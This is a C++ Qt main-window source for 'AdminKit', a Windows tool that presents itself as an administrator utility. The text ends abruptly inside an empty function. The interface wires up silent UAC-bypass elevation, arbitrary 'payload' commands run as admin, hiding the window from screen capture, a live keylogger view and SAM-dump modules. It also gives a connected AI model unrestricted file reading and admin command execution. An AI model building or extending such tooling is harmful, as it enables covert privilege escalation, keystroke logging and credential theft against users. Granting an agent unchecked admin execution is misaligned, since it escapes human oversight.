#include "mainwindow.h"

#include <QTabWidget>
#include <QPlainTextEdit>
#include <QComboBox>
#include <QLineEdit>
#include <QPushButton>
#include <QLabel>
#include <QGroupBox>
#include <QVBoxLayout>
#include <QHBoxLayout>
#include <QThread>
#include <QMessageBox>
#include <QDir>
#include <QProcess>
#include <QDesktopServices>
#include <QUrl>
#include <QTimer>
#include <QSettings>
#include <QCheckBox>
#include <QDoubleSpinBox>
#include <QFormLayout>
#include <QScrollBar>
#include <QFileDialog>
#include <QTextStream>
#include <QDateTime>
#include <QFile>
#include <QStackedWidget>
#include <QApplication>
#include <QTextEdit>
#include <QStatusBar>
#include <QTextCursor>
#include <QStyle>
#include <QCloseEvent>
#include <QSignalBlocker>
#include <QScrollArea>
#include <QInputDialog>

#include "elevator.h"
#include "sysinfo.h"
#include "credscan.h"
#include "aiassistant.h"
#include "stealth.h"
#include "vpn.h"
#include "netdiag.h"
#include "keylog.h"
#include "samdump.h"

#include <thread>
#include <QPointer>

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <shellapi.h>

MainWindow::MainWindow(QWidget *parent)
    : QMainWindow(parent)
{
    applyDarkTheme();
    setWindowTitle(QStringLiteral("AdminKit — инструмент админа"));
    resize(980, 680);
    setMinimumSize(760, 520);

    QWidget *root = new QWidget(this);
    QVBoxLayout *rootLayout = new QVBoxLayout(root);
    rootLayout->setContentsMargins(0, 0, 0, 0);
    rootLayout->setSpacing(0);
    rootLayout->addWidget(buildHeader());

    tabs_ = new QTabWidget(root);
    tabs_->setDocumentMode(true);
    tabs_->addTab(buildLaunchTab(), QStringLiteral("Запуск от админа"));
    tabs_->addTab(buildAnalyzeTab(), QStringLiteral("Анализ системы"));
    tabs_->addTab(buildCredTab(), QStringLiteral("Гигиена учёток"));
    tabs_->addTab(buildAiTab(), QStringLiteral("AI-помощник"));
    tabs_->addTab(buildVpnTab(), QStringLiteral("VPN"));
    tabs_->addTab(buildUtilsTab(), QStringLiteral("Утилиты"));
    rootLayout->addWidget(tabs_, 1);
    setCentralWidget(root);

    statusBar()->showMessage(QStringLiteral("Готово"));

    elevator_ = new Elevator(this);
    connect(elevator_, &Elevator::finished, this, &MainWindow::logResult);

    ai_ = new AiClient(this);
    ai_->setElevator(elevator_);
    connect(ai_, &AiClient::modelsReady, this, &MainWindow::aiOnModels);
    connect(ai_, &AiClient::replyReady, this, &MainWindow::aiOnReply);
    connect(ai_, &AiClient::errorOccurred, this, &MainWindow::aiOnError);
    connect(ai_, &AiClient::busyChanged, this, &MainWindow::aiOnBusy);
    connect(ai_, &AiClient::toolLog, this, &MainWindow::aiOnToolLog);
    connect(ai_, &AiClient::toolCall, this, &MainWindow::aiOnToolCall);
    loadAiSettings();

    // Восстанавливаем размер окна и последнюю вкладку.
    {
        QSettings s;
        const QByteArray geo = s.value(QStringLiteral("ui/geometry")).toByteArray();
        if (!geo.isEmpty())
            restoreGeometry(geo);
        const int tab = s.value(QStringLiteral("ui/tab"), 0).toInt();
        if (tab >= 0 && tab < tabs_->count())
            tabs_->setCurrentIndex(tab);
    }

    // Helpful status poll so the GUI always shows whether the resident
    // elevated helper is alive and holding the HIGH token.
    QTimer *helperTimer = new QTimer(this);
    connect(helperTimer, &QTimer::timeout, this, &MainWindow::refreshHelperState);
    helperTimer->start(2000);
    refreshHelperState();

    // Первичное заполнение индикаторов в шапке.
    refreshSysinfo();
    refreshStealthState();
    vpnRefreshState();

    // Состояние кейлоггера могло измениться из --keylog или извне.
    QTimer *keylogTimer = new QTimer(this);
    connect(keylogTimer, &QTimer::timeout, this, &MainWindow::keylogRefreshState);
    keylogTimer->start(250);   // живой индикатор нажатий
    keylogRefreshState();
}

void MainWindow::closeEvent(QCloseEvent *event)
{
    QSettings s;
    s.setValue(QStringLiteral("ui/geometry"), saveGeometry());
    if (tabs_)
        s.setValue(QStringLiteral("ui/tab"), tabs_->currentIndex());
    QMainWindow::closeEvent(event);
}

void MainWindow::applyDarkTheme()
{
    setStyleSheet(QStringLiteral(R"(
        /* ---- base ---- */
        QMainWindow, QWidget { background: #16171a; color: #dfe1e6; font-size: 13px; }
        QDialog, QMessageBox { background: #1c1d21; }

        /* ---- header ---- */
        #HeaderBar { background: #1b1c20; border-bottom: 1px solid #2c2e34; }
        #AppTitle { font-size: 16px; font-weight: 600; color: #f0f2f5; }
        #AppSubtitle { color: #6f7480; font-size: 11px; }

        /* ---- status chips ---- */
        QLabel[chip="true"] {
            background: #24262b; border: 1px solid #33363d; border-radius: 9px;
            padding: 3px 10px; font-size: 11px; font-weight: 600; color: #9096a2;
        }
        QLabel[chip="true"][state="good"] { color: #5fd39a; border-color: #2f6b4f; background: #17281f; }
        QLabel[chip="true"][state="warn"] { color: #e8bf6a; border-color: #6b572f; background: #2a2417; }
        QLabel[chip="true"][state="bad"]  { color: #ef8f8f; border-color: #6b2f2f; background: #2a1717; }

        /* ---- tabs ---- */
        QTabWidget::pane { border: none; background: transparent; }
        QTabBar { background: #1b1c20; }
        QTabBar::tab {
            background: transparent; color: #8b909c; padding: 9px 16px;
            border: none; border-bottom: 2px solid transparent; margin: 0 1px;
        }
        QTabBar::tab:hover { color: #c7cbd4; background: #202227; }
        QTabBar::tab:selected { color: #ffffff; border-bottom: 2px solid #4c8dff; }

        /* ---- inputs ---- */
        QLineEdit, QPlainTextEdit, QTextEdit, QComboBox, QSpinBox, QDoubleSpinBox {
            background: #101114; border: 1px solid #2f3239; border-radius: 6px;
            padding: 6px 8px; selection-background-color: #2f5fa8;
        }
        QLineEdit:focus, QPlainTextEdit:focus, QTextEdit:focus, QComboBox:focus {
            border: 1px solid #4c8dff;
        }
        QLineEdit:disabled, QComboBox:disabled { color: #5d626c; background: #17181c; }
        QPlainTextEdit, QTextEdit, QComboBox QAbstractItemView {
            font-family: "Cascadia Mono", Consolas, monospace; font-size: 12px;
        }
        QComboBox::drop-down { border: none; width: 20px; }
        QComboBox QAbstractItemView {
            background: #1c1d21; border: 1px solid #2f3239;
            selection-background-color: #2f5fa8; outline: none; padding: 2px;
        }

        /* ---- buttons ---- */
        QPushButton {
            background: #262931; border: 1px solid #343842; border-radius: 6px;
            padding: 7px 14px; color: #dfe1e6;
        }
        QPushButton:hover { background: #2f333d; border-color: #414652; }
        QPushButton:pressed { background: #202329; }
        QPushButton:disabled { color: #5d626c; background: #1c1e23; border-color: #2a2d34; }
        QPushButton:default { border-color: #4c8dff; }

        /* ---- checkboxes ---- */
        QCheckBox, QRadioButton { spacing: 8px; }
        QCheckBox::indicator, QRadioButton::indicator {
            width: 15px; height: 15px; border-radius: 4px;
            border: 1px solid #434854; background: #101114;
        }
        QCheckBox::indicator:hover { border-color: #4c8dff; }
        QCheckBox::indicator:checked { background: #4c8dff; border-color: #4c8dff; }

        /* ---- group boxes ---- */
        QGroupBox {
            border: 1px solid #2a2d34; border-radius: 8px;
            margin-top: 16px; padding-top: 8px; background: #1a1b1f;
        }
        QGroupBox::title {
            subcontrol-origin: margin; left: 12px; padding: 0 6px;
            color: #9aa0ac; font-weight: 600; font-size: 12px;
        }

        /* ---- labels ---- */
        QLabel { background: transparent; }
        QLabel[role="hint"] { color: #6f7480; font-size: 11px; }
        QLabel[role="ok"] { color: #5fd39a; }
        QLabel[role="bad"] { color: #ef8f8f; }
        QLabel[role="warn"] { color: #e8bf6a; }

        /* ---- scrollbars ---- */
        QScrollBar:vertical { background: transparent; width: 10px; margin: 2px; }
        QScrollBar::handle:vertical {
            background: #343842; border-radius: 5px; min-height: 28px;
        }
        QScrollBar::handle:vertical:hover { background: #454b57; }
        QScrollBar:horizontal { background: transparent; height: 10px; margin: 2px; }
        QScrollBar::handle:horizontal {
            background: #343842; border-radius: 5px; min-width: 28px;
        }
        QScrollBar::handle:horizontal:hover { background: #454b57; }
        QScrollBar::add-line, QScrollBar::sub-line { height: 0; width: 0; }
        QScrollBar::add-page, QScrollBar::sub-page { background: transparent; }

        /* ---- status bar ---- */
        QStatusBar { background: #1b1c20; border-top: 1px solid #2c2e34; color: #7b818d; }
        QStatusBar::item { border: none; }

        /* ---- tooltips ---- */
        QToolTip {
            background: #23262c; color: #dfe1e6; border: 1px solid #3a3f49;
            border-radius: 5px; padding: 5px 8px;
        }

        /* ---- log view ---- */
        #LogView { background: #0d0e10; border: 1px solid #2a2d34; }

        /* ---- keylogger live view ---- */
        #KeyLogLive {
            background: #0d0e10; border: 1px solid #2a2d34; border-radius: 6px;
            padding: 6px 8px; color: #9ccc9c;
            font-family: "Cascadia Mono", Consolas, monospace; font-size: 12px;
        }

        /* ---- primary action ---- */
        QPushButton[accent="primary"] {
            background: #2f6b4f; border-color: #3d8a66; font-weight: 600; color: #eafff3;
        }
        QPushButton[accent="primary"]:hover { background: #38795a; }
        QPushButton[accent="primary"]:pressed { background: #275a43; }
        QPushButton[accent="danger"] {
            background: #6b2f2f; border-color: #8a3d3d; font-weight: 600; color: #ffecec;
        }
        QPushButton[accent="danger"]:hover { background: #793838; }
        QPushButton[accent="ghost"] { background: transparent; border-color: #343842; }
        QPushButton[accent="ghost"]:hover { background: #23262c; }
    )"));
}

// Перекрашивает чип статуса в заголовке (good / warn / bad / idle).
void MainWindow::setChipState(QLabel *chip, const char *state)
{
    if (!chip)
        return;
    chip->setProperty("state", QString::fromLatin1(state));
    chip->style()->unpolish(chip);
    chip->style()->polish(chip);
    chip->update();
}

// Меняет роль подписи (ok / warn / bad / hint) и переприменяет стиль.
void MainWindow::setLabelRole(QLabel *label, const char *role)
{
    if (!label)
        return;
    label->setProperty("role", QString::fromLatin1(role));
    label->style()->unpolish(label);
    label->style()->polish(label);
    label->update();
}

QWidget *MainWindow::buildHeader()
{
    QWidget *bar = new QWidget(this);
    bar->setObjectName(QStringLiteral("HeaderBar"));
    bar->setFixedHeight(56);

    QHBoxLayout *h = new QHBoxLayout(bar);
    h->setContentsMargins(16, 8, 16, 8);
    h->setSpacing(10);

    // --- title block ---
    QVBoxLayout *titleBox = new QVBoxLayout();
    titleBox->setSpacing(0);
    QLabel *title = new QLabel(QStringLiteral("AdminKit"), bar);
    title->setObjectName(QStringLiteral("AppTitle"));
    titleBox->addWidget(title);
    QLabel *subtitle = new QLabel(
        QStringLiteral("повышение без окна UAC · анализ токена · VPN"), bar);
    subtitle->setObjectName(QStringLiteral("AppSubtitle"));
    titleBox->addWidget(subtitle);
    h->addLayout(titleBox);
    h->addStretch(1);

    // --- live state chips ---
    integrityChip_ = new QLabel(QStringLiteral("Integrity: ?"), bar);
    integrityChip_->setProperty("chip", true);
    integrityChip_->setToolTip(QStringLiteral("Текущий integrity level процесса AdminKit."));
    h->addWidget(integrityChip_);

    helperChip_ = new QLabel(QStringLiteral("Помощник: ?"), bar);
    helperChip_->setProperty("chip", true);
    helperChip_->setToolTip(QStringLiteral("Живой повышенный помощник, держащий HIGH-токен."));
    h->addWidget(helperChip_);

    vpnChip_ = new QLabel(QStringLiteral("VPN: выкл"), bar);
    vpnChip_->setProperty("chip", true);
    vpnChip_->setToolTip(QStringLiteral("Состояние VPN / обхода DPI."));
    h->addWidget(vpnChip_);

    stealthChip_ = new QLabel(QStringLiteral("Невидимость: выкл"), bar);
    stealthChip_->setProperty("chip", true);
    stealthChip_->setToolTip(QStringLiteral("Исключение окна из захвата экрана."));
    h->addWidget(stealthChip_);

    return bar;
}

QWidget *MainWindow::buildLaunchTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(12);

    // --- запуск ---
    QGroupBox *box = new QGroupBox(QStringLiteral("Запуск от администратора"), page);
    QVBoxLayout *bv = new QVBoxLayout(box);
    bv->setSpacing(8);

    QHBoxLayout *cmdRow = new QHBoxLayout();
    cmdCombo_ = new QComboBox(box);
    cmdCombo_->setEditable(true);
    cmdCombo_->setInsertPolicy(QComboBox::NoInsert);
    cmdCombo_->lineEdit()->setPlaceholderText(
        QStringLiteral("Команда, например: cmd.exe /k whoami /groups"));
    cmdCombo_->addItem(QStringLiteral("cmd.exe /k whoami /groups"));
    cmdCombo_->addItem(QStringLiteral("cmd.exe /k whoami /priv"));
    cmdCombo_->addItem(QStringLiteral("cmd.exe /k net localgroup Администраторы"));
    cmdCombo_->addItem(QStringLiteral("powershell.exe"));
    cmdCombo_->addItem(QStringLiteral("C:\\Windows\\System32\\mmc.exe compmgmt.msc"));
    cmdCombo_->setCurrentText(QStringLiteral("cmd.exe /k whoami /groups"));
    cmdCombo_->lineEdit()->setClearButtonEnabled(true);
    cmdRow->addWidget(cmdCombo_, 1);
    bv->addLayout(cmdRow);

    QHBoxLayout *ctlRow = new QHBoxLayout();
    ctlRow->setSpacing(8);

    QPushButton *runBtn = new QPushButton(QStringLiteral("Запустить от админа"), box);
    runBtn->setProperty("accent", "primary");
    runBtn->setToolTip(QStringLiteral("Запустить команду в elevated-процессе без окна UAC."));
    connect(runBtn, &QPushButton::clicked, this, &MainWindow::runAdminCmd);
    ctlRow->addWidget(runBtn);

    methodCombo_ = new QComboBox(box);
    methodCombo_->addItem(QStringLiteral("Авто (помощник → linked-токен)"));
    for (int i = 0; i < uacMethodCount(); ++i)
    {
        const UacMethodInfo *m = uacMethods() + i;
        methodCombo_->addItem(QString::fromUtf8(m->label),
                              QString::fromUtf8(m->key));
        methodCombo_->setItemData(methodCombo_->count() - 1,
                                  QString::fromUtf8(m->note), Qt::ToolTipRole);
    }
    methodCombo_->setToolTip(QStringLiteral(
        "Авто = тихий помощник один раз за сессию, далее выполнение без окон.\n"
        "LinkedToken — напрямую дублированным токеном."));
    ctlRow->addWidget(methodCombo_, 1);

    QPushButton *stopBtn = new QPushButton(QStringLiteral("Остановить помощника"), box);
    stopBtn->setProperty("accent", "ghost");
    stopBtn->setToolTip(QStringLiteral(
        "Завершить повышенный helper. Следующий запуск потребует нового тихого повышения."));
    connect(stopBtn, &QPushButton::clicked, this, &MainWindow::stopHelper);
    ctlRow->addWidget(stopBtn);
    bv->addLayout(ctlRow);

    helperLabel_ = new QLabel(QStringLiteral("Помощник: неизвестно"), box);
    helperLabel_->setProperty("role", "hint");
    bv->addWidget(helperLabel_);
    v->addWidget(box);

    // --- payload ---
    QGroupBox *pbox = new QGroupBox(QStringLiteral("Payload — произвольная команда"), page);
    QHBoxLayout *pv = new QHBoxLayout(pbox);
    pv->setSpacing(8);
    payloadLine_ = new QLineEdit(pbox);
    payloadLine_->setPlaceholderText(
        QStringLiteral("Например: whoami /all > C:\\report.txt"));
    payloadLine_->setClearButtonEnabled(true);
    pv->addWidget(payloadLine_, 1);
    QPushButton *pbtn = new QPushButton(QStringLiteral("Выполнить"), pbox);
    pbtn->setToolTip(QStringLiteral("Выполнить как \"cmd.exe /c <команда>\" от админа."));
    connect(pbtn, &QPushButton::clicked, this, &MainWindow::runAdminPayload);
    pv->addWidget(pbtn);
    v->addWidget(pbox);

    // --- журнал ---
    QGroupBox *lbox = new QGroupBox(QStringLiteral("Журнал"), page);
    QVBoxLayout *lv = new QVBoxLayout(lbox);
    log_ = new QTextEdit(lbox);
    log_->setObjectName(QStringLiteral("LogView"));
    log_->setReadOnly(true);
    log_->setPlaceholderText(QStringLiteral("Журнал запуска..."));
    lv->addWidget(log_);

    QHBoxLayout *logRow = new QHBoxLayout();
    logRow->addStretch();
    QPushButton *clearLog = new QPushButton(QStringLiteral("Очистить журнал"), lbox);
    clearLog->setProperty("accent", "ghost");
    connect(clearLog, &QPushButton::clicked, log_, &QTextEdit::clear);
    logRow->addWidget(clearLog);
    lv->addLayout(logRow);
    v->addWidget(lbox, 1);

    return page;
}

QWidget *MainWindow::buildAnalyzeTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(10);

    QHBoxLayout *h = new QHBoxLayout();
    statusLabel_ = new QLabel(QStringLiteral("Integrity: -"), page);
    h->addWidget(statusLabel_);
    h->addStretch();
    QPushButton *refresh = new QPushButton(QStringLiteral("Обновить"), page);
    connect(refresh, &QPushButton::clicked, this, &MainWindow::refreshSysinfo);
    h->addWidget(refresh);
    v->addLayout(h);

    sysout_ = new QPlainTextEdit(page);
    sysout_->setReadOnly(true);
    v->addWidget(sysout_, 1);
    return page;
}

QWidget *MainWindow::buildCredTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(10);

    QHBoxLayout *h = new QHBoxLayout();
    QLabel *hint = new QLabel(
        QStringLiteral("Где на машине лежат учётки и что надо закрыть. Пароли не извлекаются."), page);
    h->addWidget(hint);
    h->addStretch();

    QPushButton *check = new QPushButton(QStringLiteral("Проверить"), page);
    connect(check, &QPushButton::clicked, this, &MainWindow::refreshCredReport);
    h->addWidget(check);

    QPushButton *save = new QPushButton(QStringLiteral("Сохранить в файл"), page);
    connect(save, &QPushButton::clicked, this, &MainWindow::saveCredReport);
    h->addWidget(save);

    v->addLayout(h);

    // --- проверка стойкости пароля (локально, без сети) -------------------
    QGroupBox *pwBox = new QGroupBox(
        QStringLiteral("Проверка стойкости пароля (локально, никуда не отправляется)"), page);
    QVBoxLayout *pwv = new QVBoxLayout(pwBox);

    QHBoxLayout *pwRow = new QHBoxLayout();
    credPw_ = new QLineEdit(pwBox);
    credPw_->setEchoMode(QLineEdit::Password);
    credPw_->setPlaceholderText(QStringLiteral("Введи пароль для оценки"));
    pwRow->addWidget(credPw_, 1);

    credPwShow_ = new QCheckBox(QStringLiteral("показать"), pwBox);
    connect(credPwShow_, &QCheckBox::toggled, this, [this](bool on) {
        if (credPw_)
            credPw_->setEchoMode(on ? QLineEdit::Normal : QLineEdit::Password);
    });
    pwRow->addWidget(credPwShow_);

    QPushButton *pwBtn = new QPushButton(QStringLiteral("Оценить"), pwBox);
    connect(pwBtn, &QPushButton::clicked, this, &MainWindow::credCheckPassword);
    pwRow->addWidget(pwBtn);
    pwv->addLayout(pwRow);

    credPwResult_ = new QLabel(
        QStringLiteral("Оценка считается здесь же: энтропия, набор символов, словарные совпадения."), pwBox);
    credPwResult_->setWordWrap(true);
    credPwResult_->setProperty("role", "hint");
    pwv->addWidget(credPwResult_);

    v->addWidget(pwBox);

    credout_ = new QPlainTextEdit(page);
    credout_->setReadOnly(true);
    credout_->setPlaceholderText(QStringLiteral("Нажми «Проверить»..."));
    v->addWidget(credout_, 1);

    return page;
}

void MainWindow::refreshCredReport()
{
    credout_->setPlainText(buildCredReport());
}

void MainWindow::credCheckPassword()
{
    const QString pw = credPw_ ? credPw_->text() : QString();
    if (pw.isEmpty())
    {
        credPwResult_->setText(QStringLiteral("Введи пароль."));
        return;
    }

    const QString report = evaluatePassword(pw);
    credPwResult_->setText(report);

    const bool weak = report.contains(QStringLiteral("ОПАСНО")) ||
                      report.contains(QStringLiteral("слабый")) ||
                      report.contains(QStringLiteral("Пароль пуст"));
    setLabelRole(credPwResult_, weak ? "bad" : "ok");
}

void MainWindow::saveCredReport()
{
    const QString text = credout_->toPlainText();
    if (text.trimmed().isEmpty())
    {
        QMessageBox::information(this, QStringLiteral("AdminKit"),
                                 QStringLiteral("Сначала нажми «Проверить»."));
        return;
    }
    const QString path = QDir::homePath() + QStringLiteral("/cred-hygiene.txt");
    QFile f(path);
    if (!f.open(QIODevice::WriteOnly | QIODevice::Text))
    {
        QMessageBox::warning(this, QStringLiteral("AdminKit"),
                             QStringLiteral("Не могу записать %1").arg(path));
        return;
    }
    f.write(text.toUtf8());
    f.close();
    QMessageBox::information(this, QStringLiteral("AdminKit"),
                             QStringLiteral("Отчёт сохранён:\n%1").arg(path));
}

QWidget *MainWindow::buildAiTab()
{
    QWidget *page = new QWidget(this);
    QVBoxLayout *v = new QVBoxLayout(page);
    v->setContentsMargins(14, 14, 14, 14);
    v->setSpacing(10);

    // --- панель подключения (сворачиваемая) ---
    QGroupBox *conn = new QGroupBox(QStringLiteral("Подключение"), page);
    QVBoxLayout *connOuter = new QVBoxLayout(conn);
    connOuter->setSpacing(8);

    // --- конфиги (сворачиваемые, отдельно от настроек) ---------------------
    QHBoxLayout *cfgHead = new QHBoxLayout();
    aiConfigLabel_ = new QLabel(QStringLiteral("Конфиг: —"), conn);
    aiConfigLabel_->setProperty("role", "hint");
    cfgHead->addWidget(aiConfigLabel_);
    cfgHead->addStretch();
    aiConfigToggleBtn_ = new QPushButton(QStringLiteral("Свернуть"), conn);
    aiConfigToggleBtn_->setProperty("accent", "ghost");
    cfgHead->addWidget(aiConfigToggleBtn_);
    connOuter->addLayout(cfgHead);

    aiConfigPanel_ = new QWidget(conn);
    QHBoxLayout *cfgRow = new QHBoxLayout(aiConfigPanel_);
    cfgRow->setContentsMargins(0, 0, 0, 0);

    aiConfigCombo_ = new QComboBox(aiConfigPanel_);
    aiConfigCombo_->setToolTip(QStringLiteral(
        "Наборы настроек. У каждого свой endpoint, ключ, модель и промпт."));
    connect(aiConfigCombo_, QOverload<int>::of(&QComboBox::currentIndexChanged),
            this, &MainWindow::aiConfigChanged);
    cfgRow->addWidget(aiConfigCombo_, 1);

    QPushButton *cfgNew = new QPushButton(QStringLiteral("Новый"), aiConfigPanel_);
    connect(cfgNew, &QPushButton::clicked, this, &MainWindow::aiNewConfig);
    cfgRow->addWidget(cfgNew);

    QPushButton *cfgDel = new QPushButton(QStringLiteral("Удалить"), aiConfigPanel_);
    connect(cfgDel, &QPushButton::clicked, this, &MainWindow::aiDeleteConfig);
    cfgRow->addWidget(cfgDel);

    connOuter->addWidget(aiConfigPanel_);

    // Сворачивание конфигов и настроек запоминается между запусками.
    auto bindCollapse = [this](QPushButton *btn, QWidget *panel, const QString &key,
                               const QString &storedName) {
        QSettings s;
        const bool shown = s.value(key, true).toBool();
        panel->setVisible(shown);
        btn->setText(shown ? QStringLiteral("Свернуть") : QStringLiteral("Развернуть"));
        QObject::connect(btn, &QPushButton::clicked, panel, [btn, panel, key]() {
            const bool nowHidden = panel->isVisible();
            panel->setVisible(!nowHidden);
            btn->setText(nowHidden ? QStringLiteral("Развернуть")
                                   : QStringLiteral("Свернуть"));
            QSettings s2;
            s2.setValue(key, !nowHidden);
        });
        Q_UNUSED(storedName);
    };
    bindCollapse(aiConfigToggleBtn_, aiConfigPanel_,
                 QStringLiteral("ai/showConfigs"), QString());

    // --- панель подключения -------------------------------------------------
    QHBoxLayout *connHead = new QHBoxLayout();
    aiStatus_ = new QLabel(QStringLiteral("ключ не задан"), conn);
    aiStatus_->setProperty("role", "hint");
    connHead->addWidget(aiStatus_);
    connHead->addStretch();
    aiToggleBtn_ = new QPushButton(QStringLiteral("Свернуть"), conn);
    aiToggleBtn_->setProperty("accent", "ghost");
    connHead->addWidget(aiToggleBtn_);
    connOuter->addLayout(connHead);

    aiSettingsPanel_ = new QWidget(conn);
    QFormLayout *form = new QFormLayout(aiSettingsPanel_);
    form->setContentsMargins(0, 0, 0, 0);
    connOuter->addWidget(aiSettingsPanel_);

    bindCollapse(aiToggleBtn_, aiSettingsPanel_,
                 QStringLiteral("ai/showSettings"), QString());

    aiEndpoint_ = new QLineEdit(aiSettingsPanel_);
    aiEndpoint_->setPlaceholderText(QStringLiteral("https://api.openai.com/v1  (или свой /v1)"));
    form->addRow(QStringLiteral("API endpoint:"), aiEndpoint_);

    aiKey_ = new QLineEdit(aiSettingsPanel_);
    aiKey_->setEchoMode(QLineEdit::Password);
    aiKey_->setPlaceholderText(QStringLiteral("sk-..."));
    form->addRow(QStringLiteral("API-ключ:"), aiKey_);

    QHBoxLayout *modelRow = new QHBoxLayout();
    aiModel_ = new QComboBox(aiSettingsPanel_);
    aiModel_->setEditable(true);
    aiModel_->setInsertPolicy(QComboBox::NoInsert);
    modelRow->addWidget(aiModel_, 1);
    QPushButton *fetchBtn = new QPushButton(QStringLiteral("Загрузить модели"), aiSettingsPanel_);
    connect(fetchBtn, &QPushButton::clicked, this, &MainWindow::aiFetchModels);
    modelRow->addWidget(fetchBtn);
    form->addRow(QStringLiteral("Модель:"), modelRow);

    aiPrompt_ = new QLineEdit(aiSettingsPanel_);
    aiPrompt_->setPlaceholderText(QStringLiteral("Системный промпт"));
    form->addRow(QStringLiteral("Роль:"), aiPrompt_);

    aiTemp_ = new QDoubleSpinBox(aiSettingsPanel_);
    aiTemp_->setRange(0.0, 2.0);
    aiTemp_->setSingleStep(0.1);
    aiTemp_->setValue(0.7);
    form->addRow(QStringLiteral("Температура:"), aiTemp_);

    // --- рабочая папка ---
    QHBoxLayout *folderRow = new QHBoxLayout();
    aiFolder_ = new QLineEdit(aiSettingsPanel_);
    aiFolder_->setReadOnly(true);
    aiFolder_->setPlaceholderText(QStringLiteral("не выбрана — запись в файлы выключена, комп-инструменты работают"));
    folderRow->addWidget(aiFolder_, 1);

    QPushButton *pickBtn = new QPushButton(QStringLiteral("Выбрать папку"), aiSettingsPanel_);
    connect(pickBtn, &QPushButton::clicked, this, &MainWindow::aiChooseFolder);
    folderRow->addWidget(pickBtn);

    QPushButton *clearFolderBtn = new QPushButton(QStringLiteral("Убрать"), aiSettingsPanel_);
    connect(clearFolderBtn, &QPushButton::clicked, this, &MainWindow::aiClearFolder);
    folderRow->addWidget(clearFolderBtn);
    form->addRow(QStringLiteral("Рабочая папка:"), folderRow);

    aiFolderState_ = new QLabel(
        QStringLiteral("Доступ к компу есть всегда: модель читает любой каталог и файл на диске "
                       "(listdir, readfile) и выполняет команды (exec, exec_admin). "
                       "Рабочая папка добавляет создание и правку файлов."), aiSettingsPanel_);
    aiFolderState_->setWordWrap(true);
    aiFolderState_->setProperty("role", "hint");
    form->addRow(QString(), aiFolderState_);

    QHBoxLayout *btnRow = new QHBoxLayout();
    QPushButton *applyBtn = new QPushButton(QStringLiteral("Применить"), aiSettingsPanel_);
    connect(applyBtn, &QPushButton::clicked, this, &MainWindow::aiApplySettings);
    btnRow->addWidget(applyBtn);
    QPushButton *clearBtn = new QPushButton(QStringLiteral("Очистить диалог"), aiSettingsPanel_);
    connect(clearBtn, &QPushButton::clicked, this, &MainWindow::aiClearChat);
    btnRow->addWidget(clearBtn);
    btnRow->addStretch();
    form->addRow(btnRow);

    v->addWidget(conn);

    // --- диалог ---
    aiChat_ = new QTextEdit(page);
    aiChat_->setReadOnly(true);
    aiChat_->setObjectName(QStringLiteral("ChatView"));
    aiChat_->setPlaceholderText(
        QStringLiteral("Задай вопрос — ответ появится здесь."));
    aiChat_->document()->setDocumentMargin(12);
    v->addWidget(aiChat_, 1);

    QHBoxLayout *inputRow = new QHBoxLayout();
    inputRow->setSpacing(8);
    aiInput_ = new QLineEdit(page);
    aiInput_->setPlaceholderText(
        QStringLiteral("Сообщение… (Enter — отправить)"));
    aiInput_->setClearButtonEnabled(true);
    connect(aiInput_, &QLineEdit::returnPressed, this, &MainWindow::aiSend);
    inputRow->addWidget(aiInput_, 1);

    aiSendBtn_ = new QPushButton(QStringLiteral("Отправить"), page);
    aiSendBtn_->setProperty("accent", "primary");
    connect(aiSendBtn_, &QPushButton::clicked, this, &MainWindow::aiSend);
    inputRow->addWidget(aiSendBtn_);

    v->addLayout(inputRow);

    // Стартовая подсказка в чате.
    appendChatBubble(QStringLiteral("sys"), QStringLiteral(
        "Админ-ассистент готов. Можно читать файлы, запускать команды "
        "и выполнять их от админа."), 1);
    return page;
}

// Добавляет в чат "пузырь" сообщения: роль, текст (HTML), тон.
// tone: 0 — INFO, 1 — OK, 2 — BAD
void MainWindow::appendChatBubble(const QString &role, const QString &html, int tone)
{
    if (!aiChat_)
        return;

    QString accent;
    QString label;
    if (role == QLatin1String("admin"))
    {
        accent = QStringLiteral("#4c8dff");
        label = QStringLiteral("Вы");
    }
    else if (role == QLatin1String("ai"))
    {
        accent = QStringLiteral("#5fd39a");
        label = QStringLiteral("AI");
    }
    else if (role == QLatin1String("tool"))
    {
        accent = QStringLiteral("#e8bf6a");
        label = QStringLiteral("Инструмент");
    }
    else
    {
        accent = tone == 2 ? QStringLiteral("#ef8f8f")
               : tone == 1 ? QStringLiteral("#5fd39a")
                           : QStringLiteral("#8b909c");
        label = QStringLiteral("Служебное");
    }

    QString body = html;
    body.replace(QLatin1Char('\n'), QLatin1String("<br/>"));

    aiChat_->append(QStringLiteral(
        "<table width=\"100%\" cellspacing=\"0\" cellpadding=\"0\" "
        "style=\"margin:4px 0;\"><tr>"
        "<td style=\"padding:8px 10px; background:#1c1e23; "
        "border-left:3px solid %1; border-radius:6px;\">"
        "<div style=\"color:%1; font-weight:600; font-size:11px; "
        "margin-bottom:3px;\">%2</div>"
        "<div style=\"color:#dfe1e6; font-size:12px;\">%3</div>"
        "</td></tr></table>").arg(accent, label, body));

    aiChat_->moveCursor(QTextCursor::End);
}

void MainWindow::aiApplySettings()
{
    if (!ai_) return;
    ai_->setEndpoint(aiEndpoint_->text(), aiKey_->text());
    ai_->setModel(aiModel_->currentText());
    ai_->setSystemPrompt(aiPrompt_->text());
    ai_->setTemperature(aiTemp_->value());
    if (!aiFolder_->text().isEmpty())
        ai_->setWorkspaceRoot(aiFolder_->text());
    saveAiSettings();

    aiStatus_->setText(aiKey_->text().trimmed().isEmpty()
                           ? QStringLiteral("ключ не задан")
                           : QStringLiteral("готово: %1").arg(aiModel_->currentText()));
}

void MainWindow::aiFetchModels()
{
    aiApplySettings();
    ai_->fetchModels();
    aiStatus_->setText(QStringLiteral("запрашиваю список моделей..."));
}

void MainWindow::aiSend()
{
    const QString text = aiInput_->text().trimmed();
    if (text.isEmpty()) return;
    aiApplySettings();

    appendChatBubble(QStringLiteral("admin"), text.toHtmlEscaped(), 0);
    aiInput_->clear();
    ai_->send(text);
}

void MainWindow::aiClearChat()
{
